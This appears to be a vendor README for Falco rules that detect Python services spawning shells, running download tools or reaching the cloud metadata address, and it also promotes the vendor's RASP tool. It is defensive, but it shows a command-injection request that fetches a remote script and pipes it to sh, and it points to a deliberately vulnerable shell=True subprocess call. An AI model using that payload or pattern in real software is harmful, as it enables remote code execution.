# Falco companion rules for Python services

[`eyalsec-python.rules.yaml`](eyalsec-python.rules.yaml) is a small [Falco](https://falco.org/) rule file, maintained by [EyalSec](https://eyalsec.com), that alerts when a Python service, AI agent or MCP server starts a shell, starts a download tool, or connects to the cloud metadata address. Falco sees the process-level effect of an attack. es-python shows the Python-level cause of the same moment. Used together, an alert comes with the line of code and the input behind it.

Falco is a CNCF project for runtime security on Linux hosts, containers and Kubernetes. Thank you to its maintainers; everything here builds on their rule language and default rules.

## The rules

| Rule | Fires when | Typical cause in a Python service |
|---|---|---|
| Shell spawned by Python process | `sh`, `bash`, ... starts with a Python interpreter, gunicorn, uvicorn, celery, ... as parent | Command injection through `os.system` or `subprocess` with `shell=True`; a prompt injection reaching a shell tool |
| Download or network tool spawned by Python process | `curl`, `wget`, `nc`, ... starts under a Python process, directly or through its shell | The second step of command injection: fetch a payload, connect back |
| Python process contacted cloud metadata address | A Python process connects to `169.254.169.254` | SSRF through a URL-fetching endpoint or agent tool |

## Use

```bash
# validate (no privileges needed)
falco -V eyalsec-python.rules.yaml

# load after Falco's default rules
falco -r /etc/falco/falco_rules.yaml -r eyalsec-python.rules.yaml
```

With the Helm chart, add the file under `customRules`. Programs your service starts on purpose go in the `eyalsec_python_allowed_children` list (the file shows how to append to it).

The file is self-contained and was validated with `falco --validate` on Falco 0.45.2; this repository's CI repeats that check on every push.

## Two views of one attack

The request `GET /disk?folder=reports;curl http://203.0.113.9/x|sh` reaches `subprocess.run(f"du -s {folder}", shell=True)` in [`testing/vulnerable_app.py`](../testing/vulnerable_app.py).

**Falco, around the process** (rule *Shell spawned by Python process*):

```text
Warning Shell spawned by Python process (shell=sh cmdline=sh -c du -s reports;curl http://203.0.113.9/x|sh
 parent=uvicorn parent_cmdline=uvicorn vulnerable_app:app grandparent=bash cwd=/srv/app user=app uid=1000 pid=4312 ppid=4188)
```

**es-python, inside the process with the data flow** (`es-python -m uvicorn vulnerable_app:app`): the event in your dashboard shows the source (the `folder` query parameter of the request), the sink (the command) and the call path between them, and Raise mode stops the command before it starts.

| | Falco | es-python |
|---|---|---|
| Sees | Processes, connections and files of every workload on the host | Commands, `eval`/`exec`, deserialization, queries, connections and file paths of the Python process, with the untrusted data that reached them |
| Names | Process, parent, user, container | Source, sink, the line of Python code and the call path |
| Can stop it | Alerts, and responds through Falco Talon or your own automation | Yes, with a Raise rule |
| Runs | As a host or cluster agent | Start the app with `es-python` in place of `python` |

A practical setup: Falco across the cluster for every workload, and es-python in the Python services, so that a Falco alert on a Python pod can be opened next to the event that names the request and the line.

## Run the same service under es-python

es-python is runtime application self-protection (RASP) and interactive application security testing (IAST) for Python, made by EyalSec. It runs your Django, Flask or FastAPI application, worker, script or test suite unchanged and reports or blocks SQL injection, command injection, insecure deserialization, path traversal and SSRF at the operation. Guides: [Python security guides](https://eyalsec.com/docs/python-security-guides). Start: [Quick start](https://eyalsec.com/docs/quick-start).
